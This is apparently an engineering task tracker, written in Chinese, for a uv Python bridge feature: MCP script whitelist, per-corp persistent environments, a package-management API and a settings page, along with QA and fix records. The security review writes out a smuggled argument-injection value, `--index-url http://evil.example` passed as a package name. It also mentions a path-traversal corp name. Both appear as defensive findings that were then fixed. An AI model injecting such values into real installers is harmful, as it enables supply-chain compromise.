---
id: "20260708-uv-python-bridge"
title: "DSN_32 uv Python 桥接：执行面（MCP 工具 + PEP723）+ 管理面（前端 uv 路径配置 / OS 探测 / 持久环境包管理）"
status: in-progress
assignee: lead
priority: P0
created: "2026-07-08"
updated: "2026-07-08"
tags: [uv, python-bridge, mcp, management-plane, settings-ui, dsn-32]
depends_on: ["DSN_32"]
---

# DSN_32 uv Python 桥接（执行面 + 管理面）

## 背景

DSN_32（`docs/design/DSN_32_uv_python_bridge.md`）已 **Lead 审计通过**（含两轮 designer 产出 + 一轮定向微调）。本 TODO 实施整份 DSN_32，分两个能力域：

- **执行面**（DSN_32 §1-5、G1-G6）：`corpit_run_python_script` MCP 工具 + 白名单脚本 + PEP 723 临时隔离环境 + UvManager 运行时懒下载 uv。
- **管理面**（DSN_32 §4.4-4.5、§6.5、§11-12、G7-G9，**用户本轮新增需求**）：前端设置页配置 uv 路径（含 OS 探测）+ corp 专用持久 Python 环境的包管理（list/install/uninstall）。

两条面**解耦**：管理面 API 属 Corp 操作员权限域，不暴露给 Agent MCP 工具，不破坏执行面「禁止任意代码执行」红线（§6.1/§6.5）。共享基础是 `UvManager`（同一 struct/文件，执行面 + 管理面方法共存）。

## 设计依据

`docs/design/DSN_32_uv_python_bridge.md`（Lead 审计通过，第三轮微调后自洽）。关键约束：
- uv 二进制路径解析三档优先级：用户显式指定（`app_settings` 表 `uv.binary_path`）> OS 探测（`exec.LookPath`）> Corpit 自下载（`GetOrInstallUv`）。
- `ResolveUvBinary(ctx, explicitPath, allowDownload bool)`：只读操作（GetUvStatus/List...）传 `false`（tier3 仅 `os.Stat`，**绝不下载**）；写操作（Create/Install/Uninstall）传 `true`。
- `UvManager` 是 **Engine 持有的进程级共享单例**（`h.eng.UvManager`），handler 禁止 `mcp.NewUvManager()`——否则 per-corp 互斥锁 `pipOpsMu sync.Map`（实例字段）不跨请求共享，串行化失效。
- 持久环境 **per-corp**：`~/.corpit/corps/{corp}/uv-env/`（遵循 DSN_15）。
- 包安装 **同步等待**（300s 超时），per-corp 互斥锁串行化写操作。
- 脚本消费持久环境属 **future**（N6），本期 `corpit_run_python_script` 仍走 PEP 723 临时环境。

## Kanban 看板

```mermaid
kanban
  todo[待办]
  inprogress[进行中]
  verify[待验证]
    t1t6[P0-后端: paths + UvManager + app_settings + Engine + handlers + 路由]@{ priority: Very High }
    t7[P0-前端: PythonBridgeSettings.vue + 接线]@{ priority: Very High }
    t8[P1-后端: tools_python.go MCP 工具 + 白名单]
    t9[P1-后端: fetch_url_text.py 验证脚本]
    t10[P1-文档: python-bridge.md skill]
  blocked[阻塞]
  done[已完成]
```

## 子任务

### P0 — 管理面 + 共享基础（用户核心需求）

#### [x] T1：config/paths.go 路径函数（DSN_32 §4.3）

- [x] 新增 `BinDir()`、`UvPath()`（含 Windows `uv.exe` 分支）、`PyscriptsDir()`
- [x] 新增 `CorpUvEnvDir(corpName)`、`CorpUvEnvPython(corpName)`（Unix `bin/python` / Windows `Scripts\python.exe`）
- [x] `paths_test.go` 覆盖以上（含 Windows 分支用 GOOS 切换或条件断言）

#### [x] T2：UvManager 全套方法（DSN_32 §4.2.1 + §4.4）

一个文件 `internal/uvbridge/uv_manager.go`（从 mcp 移到独立包避免 import cycle，见回报），含执行面 + 管理面全部方法：

- [x] 执行面核心：`GetOrInstallUv`（pin `0.11.28`、平台探测 `detectPlatformAsset`、下载 + SHA256 校验 + 解压 + chmod）、`RunScript`（`uv run --script` + stdout JSON 解析）、`ScriptResult` 类型、`uvVersion`/`uvBaseURL` 常量
- [x] 管理面解析：`ResolveUvBinary(ctx, explicitPath, allowDownload)`（三档 + tier3 按 allowDownload 分支）、`DetectSystemUv`、`getUvVersion`、`UvBinaryResolution`/`SystemUvDetection` 类型
- [x] 管理面持久环境：`CreatePersistentEnv`（`uv venv`）、`PersistentEnvExists`
- [x] 管理面 pip：`PipList`/`PipInstall`/`PipUninstall`（`--python {env_python}`）、`parsePipList`（跳过表头 + 分隔线 `-----`）、`PipPackage` 类型、`ErrEnvNotInitialized` sentinel
- [x] 并发：`pipOpsMu sync.Map` + 导出的 `CorpLock(corpName) func()`
- [x] `NewUvManager()` 无参构造（签名不变，只在 `NewEngine` 调一次）
- [x] `uv_manager_test.go`：下载/校验用 `httptest.Server` mock（不依赖真实网络）、`parsePipList` 用真实 uv 0.11.28 输出样本（含表头+分隔线+数据行）、三档路径解析 mock、install/uninstall exit code、并发锁

#### [x] T3：app_settings 表 + AppSettingsRepo（DSN_32 §4.5.2）

- [x] `internal/storage/migrations.go`：全局 DB 新增 `app_settings(key, value, updated_at)` 表 DDL（`CREATE TABLE IF NOT EXISTS`）
- [x] `internal/storage/repository/app_settings_repo.go`：`Get`（空值为 ""、非 error）、`Set`（UPSERT）
- [x] `app_settings_repo_test.go` 单测

#### [x] T4：Engine 接线（DSN_32 §4.4.5）

- [x] `internal/engine/engine.go`：`Engine` 新增 `UvManager engine.UvBridge`（接口，*uvbridge.UvManager 在生产实现）+ `AppSettingsRepo *repository.AppSettingsRepo` 字段
- [x] `NewEngine`：`eng.UvManager = uvbridge.NewUvManager()`（一次）+ 从 `globalDB` 构造 `AppSettingsRepo`
- [x] **实施前核实**（DSN_32 §12.2 注意项 5）：`CorpManager.GetCorpName` **不存在**；等价 API 是 `CorpManager.GetCorp(ctx, corpID)` 返回 `*repository.Corp`，handler 用 `corp.Name` 字段。已据此调整 handler（见 `resolveCorpName` 辅助）。

#### [x] T5：python_env_handlers.go（DSN_32 §12.2）

- [x] 新建 `internal/api/handlers/python_env_handlers.go`，8 个 handler 挂 `*Handler`：`GetUvStatus`/`SetUvPath`/`DetectSystemUv`/`CreatePythonEnv`/`GetPythonEnvStatus`/`ListPythonPackages`/`InstallPythonPackage`/`UninstallPythonPackage`
- [x] DTO：`uvBinaryStatusDTO`/`setUvPathReq`/`systemUvDTO`/`pythonEnvStatusDTO`/`pipPackageDTO`/`installPackageReq`
- [x] **全部用 `h.eng.UvManager`（共享单例），禁止 `mcp.NewUvManager()`** —— 用 `engine.UvBridge` 接口注入 stub 测试，生产仍是 `*uvbridge.UvManager` 单例
- [x] 只读 handler（GetUvStatus/DetectSystemUv/GetPythonEnvStatus/ListPythonPackages）`allowDownload=false`；写 handler（Create/Install/Uninstall）`allowDownload=true` —— 测试 `TestGetUvStatus_ReadOnlyNeverDownloads` / `TestInstallPythonPackage_WriteAllowsDownloadAndLocks` 等显式断言此分流
- [x] 超时：Create 120s / List 30s / Install 300s / Uninstall 60s（`context.WithTimeout`）
- [x] 写操作前 `unlock := h.eng.UvManager.CorpLock(corpName); defer unlock()` —— 测试用 `stubUv.corpLockUnlock` 计数器验证 unlock 调用一次
- [x] install/uninstall 写审计日志（`h.logger.Info`，含 corp + packages + 结果；DSN 说 `h.eng.Logger`，但 engine 包无私有 `Logger` 字段导出，故用 handler 自己的 `*slog.Logger`，与现有 handler 一致）
- [x] `python_env_handlers_test.go`：mock UvManager + AppSettingsRepo，覆盖只读/写 allowDownload 分流、未初始化环境（412）、uv 不可用（503）、并发锁调用（19 测试全绿）

#### [x] T6：server.go 路由注册（DSN_32 §12.1）

- [x] `internal/api/server.go` `setupRoutes()` 注册 8 条路由（`/settings/uv` × 3 + `/corps/:id/python-env` × 5）

#### [v] T7：前端 PythonBridgeSettings.vue + 接线（DSN_32 §11）✅ engineer 完成（30 新测试绿：18 组件 + 12 API client；i18n 沿用硬编码与现有 settings 分项一致；computed `envExists` 绕模板类型窄化；销毁环境按钮因缺 API 端点暂跳过，见「待补缺口」）

- [ ] 新建 `web/src/views/settings/PythonBridgeSettings.vue`（三区：uv 路径配置 / corp 选择器 / 持久环境+包管理），参照 `ProvidersSettings.vue`/`MemorySettings.vue` 模式
- [ ] `web/src/views/SettingsView.vue`：菜单新增 `python-bridge` 条目（icon `Package`）
- [ ] `web/src/router/index.ts`：`/settings/python-bridge` 路由
- [ ] `web/src/api/client.ts`：`getUvStatus`/`setUvPath`/`detectSystemUv`/`createPythonEnv`/`getPythonEnvStatus`/`listPythonPackages`/`installPythonPackage`/`uninstallPythonPackage`
- [ ] `web/src/types/index.ts`：`UvBinaryStatus`/`SystemUvDetection`/`PythonEnvStatus`/`PipPackage`
- [ ] `web/src/i18n/zh-CN.ts` + `en-US.ts`：`settings.pythonBridge` 等 key
- [ ] 安装时显示供应链风险警告（§6.5）+ loading 反馈 + 成功后刷新列表
- [ ] 前端单测：组件渲染 + API client 调用（mock fetch）

### P1 — 执行面专属（DSN_32 完整性，依赖 T1/T2）

#### [x] T8：tools_python.go MCP 工具（DSN_32 §4.2.2）

- [x] 新建 `internal/mcp/tools_python.go`：`corpit_run_python_script` 工具注册 + `scriptWhitelist`（硬编码 map）+ `getScriptWhitelistEnum()`（schema enum）
- [x] 白名单只含 `fetch_url_text`；handler 精确匹配查表、args JSON 序列化为单 argv（不经 shell）
- [x] `tools_python_test.go`：白名单拒绝、参数校验、正常路径（mock UvManager.RunScript）—— 12 测试含 path-traversal 拒绝
- [x] 工具注册接入 `registerAllTools()`（确认 `registerPythonTools` 被调用）

#### [x] T9：fetch_url_text.py 验证脚本（DSN_32 §4.2.3）

- [x] 新建 `internal/mcp/pyscripts/fetch_url_text.py`（PEP 723 声明 httpx、`--json-args` 入参、结构化 JSON stdout、异常捕获 `exit(1)`、timeout 30s、1MB 截断）

#### [x] T10：python-bridge.md skill（DSN_32 §5）

- [x] 新建 `docs/skills/python-bridge.md`（DSN_24/DSN_6 当前为 DSN_6 workspace-skill 模式 + DSN_24 未实施；按 DSN_6 约定产出参考模板，附挂载说明）

## 验收标准（DSN_32 §8）—— QA live 端到端验收（2026-07-08）

### A. 编译与单测

- [x] `go build ./...` exit 0；`go vet ./...` 无警告
- [x] `go test ./internal/uvbridge/... ./internal/config/... ./internal/storage/... ./internal/api/handlers/... ./internal/mcp/...` 全绿（331 passed / 6 包）
- [x] `go test -race ./internal/uvbridge/... ./internal/mcp/...` 无 race（68 passed / 2 包，验 per-corp 锁 + sync.Map）
- [x] vitest 前端测试：371 passed / 1 pre-existing failed（`has a root chat route`，与 DSN_32 无关，见下方归因）
- [x] engine 包核实：`TestChatRoomManager_SearchMessages_NoResults` 失败（"no such column: keyword"，FTS5 升级行为变化）—— chatroom_test.go 未被 DSN_32 触及，engine.go diff 仅加 UvBridge 接口 + 2 字段，**pre-existing 与 DSN_32 无关**

### B. live 端到端（核心，原始命令均通过）

- [x] **GET 只读绝不下载**（关键回归点）：3 次 `GET /api/v1/settings/uv` 各 7-11ms 秒回，source="system"，`~/.corpit/bin/` 始终未创建
- [x] **OS 探测**：`POST /api/v1/settings/uv/detect` 返回 found=true，正确探测到 PATH 上的 uv（0.11.9），9ms
- [x] **uv 冷启动下载**：B10 live 测试时 `UvManager.GetOrInstallUv` 实际下载了 uv 0.11.28（pin 版本正确）到 `~/.corpit/bin/uv`（52MB Mach-O arm64 可执行），SHA256 校验+解压+chmod 全过；幂等性测试第二次调用 0.00s 无重复下载
- [x] **持久环境创建**：`POST /api/v1/corps/:id/python-env` 43ms 完成，`~/.corpit/corps/Corpit IT/uv-env/bin/python` 存在（符号链接到 cpython-3.14.0），二次 POST 幂等 200
- [x] **真实 PyPI 安装**（核心 live）：`POST .../packages {"packages":["httpx"]}` 730ms 从真实 PyPI 装上 httpx 0.28.1 + 5 个依赖；`GET .../packages` 正确列 6 包（parsePipList 解析真实 uv 输出正确）；`DELETE .../packages/httpx` 17ms 成功，list 中 httpx 消失
- [x] **显式路径配置**：PUT 真实路径 → source="explicit"；PUT 不存在路径 → 400；清空 → 降级回 system
- [x] **未初始化环境 412**：对新 corp `GET .../packages` → 412 "persistent environment not initialized; POST /python-env first"
- [x] **执行面 MCP fetch_url_text**（live 测试 `go test -tags=live`）：完整链路 handleRunPythonScript → 真实 UvManager.RunScript → uv run --script → PEP 723 自动装 httpx → 真实 example.com，返回 status_code=200, content_len=559, error=null
- [x] **非白名单拒绝**（live）：调 `corpit_run_python_script(script_name="evil_rm_rf")` 正确拒绝 "script not whitelisted: evil_rm_rf (allowed: [fetch_url_text])"
- [~] **审计日志**（部分通过）：`serve.log` 含 `python package installed/uninstalled` 日志（含 corp + packages + event），但 **未写入 audit_log DB 表，`GET /api/v1/logs` 看不到**（实现用 `h.logger.Info` slog，非 audit DB；T5 自报妥协，DSN §4.5 原期望进 /logs）

### C. 防御性同族扫描（通过，含 1 个 P1 隐患）

- [x] 锁：handler 正确用 `h.eng.UvManager` 共享单例 + CorpLock（line 332/382），sync.Map 实例级正确
- [x] context 超时：所有 exec 用 ctx；handler 显式 WithTimeout（Create 120s / List 30s / Install 300s / Uninstall 60s）
- [x] 路径穿越：RunScript 的 scriptName 严格白名单匹配，无穿越面；extractArchive 用 `filepath.Base` 防 zip slip
- [x] shell 注入：所有 exec.CommandContext 都用 argv 数组不经 shell；argsJSON 作为单 argv 元素
- [x] parsePipList：真实 uv 0.11.28 输出（表头 + `---` 分隔线 + 多列对齐），跳过 header 与分隔线正确；"Using Python..." 在 stderr 不污染 stdout 解析
- [x] 并发：install/uninstall 在 CorpLock 内串行化，list 只读不持锁可并发
- [!] **P1 隐患（新发现）**：`packages` 数组无 flag 校验—— `{"packages":["--index-url","http://evil.example"]}` 会被 uv 解释为 flag（实测触发 uv 尝试连接恶意 index），存在供应链攻击向量。建议加包名格式校验或在 `uv pip install` 后加 `--` 分隔
- [-] P2 隐患（已知，非 DSN_32 新引入）：`PyscriptsDir()` 返回相对路径 `internal/mcp/pyscripts`，依赖进程 cwd；非项目根启动时 fetch_url_text 找不到。代码注释已标 future go:embed
- [-] P2 隐患（已知，pre-existing）：CreateCorp 不校验 corp name，corpName 含 "../" 会在 CorpUvEnvDir 拼接时穿越；非 DSN_32 引入

### QA 结论

**P0 管理面 + P1 执行面验收通过**（含 live 端到端）。功能正确性、安全防注入（白名单/argv/SHA256）、并发锁、HTTP 流式下载、真实 PyPI 安装、持久环境隔离全部 live 验证通过。

**遗留**（不阻塞 done，建议 Lead 决策是否打回或后续批次补）：
1. ~~**审计日志未进 audit_log DB 表**（验收标准原期望 `GET /api/v1/logs` 可见，实际只在 slog/serve.log）—— T5 已自报妥协~~ **已修复 2026-07-08（见下方修复记录）**
2. ~~**packages 数组 flag 注入 P1 隐患**（新发现，建议本批或下批修）~~ **已修复 2026-07-08（见下方修复记录）**
3. **前端 UI 三区 + 操作流程**：未做浏览器交互验收（仅 API 端到端 + 单测覆盖 18 组件 + 12 API client 测试）；如需 UI 视觉验收请单独派 designer/qa
4. **DELETE /corps/:id/python-env（销毁环境）**：T7 自报跳过（DSN §12 漏路由），待补任务已在「待补缺口」记录

### 修复记录（2026-07-08，QA 验收后 P1+P2+P3 批次）

| 项 | 问题 | 修复 | 位置 | 验证 |
|----|------|------|------|------|
| P1 | `packages` 数组无 flag 校验，`--index-url http://evil` 等被 uv 解释为 flag，供应链攻击向量 | 1) `ValidatePackageName` 正则白名单（PEP 508 子集：name+extras+单段版本约束，拒绝任何 `-` 开头）；2) PipInstall argv 加 `--` 分隔符双保险（`uv pip install --python <env> -- <pkgs>`） | `internal/api/handlers/python_env_handlers.go`（正则+校验+handler 调用）、`internal/uvbridge/uv_manager.go`（PipInstall `--`） | live：5 种 flag 变种全返回 400 + 无 evil 连接；正常包名 six/six>=1.0 返回 200 装成功；单测 32 case 表驱动 + 3 handler 级 |
| P2 | install/uninstall 审计只写 slog，`GET /api/v1/logs` 看不到 | `logPipEvent` 改双 sink：slog（serve.log，保留）+ `h.eng.AuditLogger.Log`（audit_logs DB 表，新增）。action 规范化为 `python_package.installed/uninstalled/install_failed/uninstall_failed`；detail JSON 含 corp+packages(+error)。复用现有 `AuditLogger.Log(ctx, agentID, action, detail)` 机制 | `internal/api/handlers/python_env_handlers.go`（logPipEvent 重写 + 4 调用点传 ctx+规范化 action） | live：install/uninstall/install_failed 后 `GET /api/v1/logs` 均可见对应记录，`?action=python_package.installed` filter 工作；单测 3 个 audit log 验证 |
| P3 | `DetectSystemUv()` 内部用 `context.Background()`，不响应请求取消 | `DetectSystemUv(ctx context.Context)` 接收请求 ctx，传给 `getUvVersion`；保留 5s 防御性上界 timeout。`engine.UvBridge` 接口签名同步更新。所有调用点（handler `DetectSystemUv` + `ResolveUvBinary` 内部 + 3 测试 stub）传 ctx | `internal/uvbridge/uv_manager.go`、`internal/engine/engine.go`（接口）、`internal/api/handlers/python_env_handlers.go`（handler）、3 个测试文件 stub | build 通过；uvbridge/handlers/mcp/engine 测试全绿；race 测试通过 |

**自测结果**：
- `go build ./...` exit 0；`go vet ./...` 无警告
- `go test ./internal/uvbridge/... ./internal/api/handlers/... ./internal/engine/... ./internal/mcp/...` → 908 passed / 1 failed（pre-existing `TestChatRoomManager_SearchMessages_NoResults` FTS5，与本次无关）
- `go test -race ./internal/uvbridge/...` → 23 passed 无 race
- vitest → 371 passed / 1 pre-existing failed（`has a root chat route`，与本次无关）
- P1/P2 live 端到端复验全通过（独立 8099 端口 + 隔离 CORPIT_HOME）

## 备注

### 关键代码位置
- 后端核心：`internal/config/paths.go`、`internal/mcp/uv_manager.go`（新建）、`internal/mcp/tools_python.go`（新建，P1）
- 后端管理面：`internal/storage/repository/app_settings_repo.go`（新建）、`internal/api/handlers/python_env_handlers.go`（新建）、`internal/api/server.go`、`internal/engine/engine.go`
- 前端：`web/src/views/settings/PythonBridgeSettings.vue`（新建）、`web/src/views/SettingsView.vue`、`web/src/router/index.ts`、`web/src/api/client.ts`、`web/src/types/index.ts`、`web/src/i18n/*.ts`
- DSN：`docs/design/DSN_32_uv_python_bridge.md`（§4.4 UvManager 扩展、§4.5 持久环境、§11 前端、§12 API 是实施依据）

### Lead 决策（审计结论）
1. 管理面/执行面解耦；包管理不暴露 Agent MCP，不破坏 §6.1 红线。
2. uv 路径三档优先级（显式 > OS > 自下载）；`ResolveUvBinary(allowDownload)` 区分只读/写。
3. `UvManager` 进程级共享单例（`h.eng.UvManager`），禁止 handler 内 `NewUvManager()`（修锁失效 bug）。
4. 持久环境 per-corp（DSN_15）；同步安装 300s；per-corp 互斥锁串行化写。
5. 脚本消费持久环境 = future（本期 PEP 723 不变）。
6. 本期 P0 = 管理面（用户核心需求），P1 = 执行面（DSN 完整性）。若 engineer 被截断，**P0 优先交付**，P1 可后续批次补。

### 派发策略
- **并行两路**：后端 engineer（T1-T6 + T8-T9，同包连贯避免冲突）+ 前端 engineer（T7 + T10，基于 DSN §11-12 契约可先 mock 开发，联调等后端 API）。
- 后端 T1-T4（共享基础）是所有依赖根；T5-T6 + T8-T9 依赖 T1-T4。
- 完成后派 qa 做 live 端到端验收（重点：GET 只读不下载、per-corp 锁、真实 PyPI 安装）。

### 待补缺口（实施中发现）

- **`DELETE /corps/:id/python-env`（销毁持久环境）**：DSN_32 §11.1 设计了"销毁环境"按钮，但 §12 API 路由清单漏了对应端点（DSN 内部不一致）。前端 engineer 正确跳过。**Lead 决策：补**——用户需求含"删除"，§11.1 已有 UI 设计意图，实现简单（`os.RemoveAll(CorpUvEnvDir(corp))` + 审计日志）。后端 engineer 完成本批次后，作为追加任务补：handler `DestroyPythonEnv` + 路由 + UvManager `DestroyPersistentEnv`（或直接 handler 调 os.RemoveAll）+ 前端补"销毁环境"按钮（含危险操作确认）+ DSN §12 补路由条目。优先级 P1（不阻塞 P0 管理面核心 CRUD）。

### 不做的事（本批）
- 脚本消费持久环境（DSN_32 N6，future）
- 环境导出/导入 requirements.txt（N7）
- 多 Python 版本切换（N8）
- uv 自动升级（N4）
- `uv pip install --report` 富反馈、异步安装任务（§10 future）
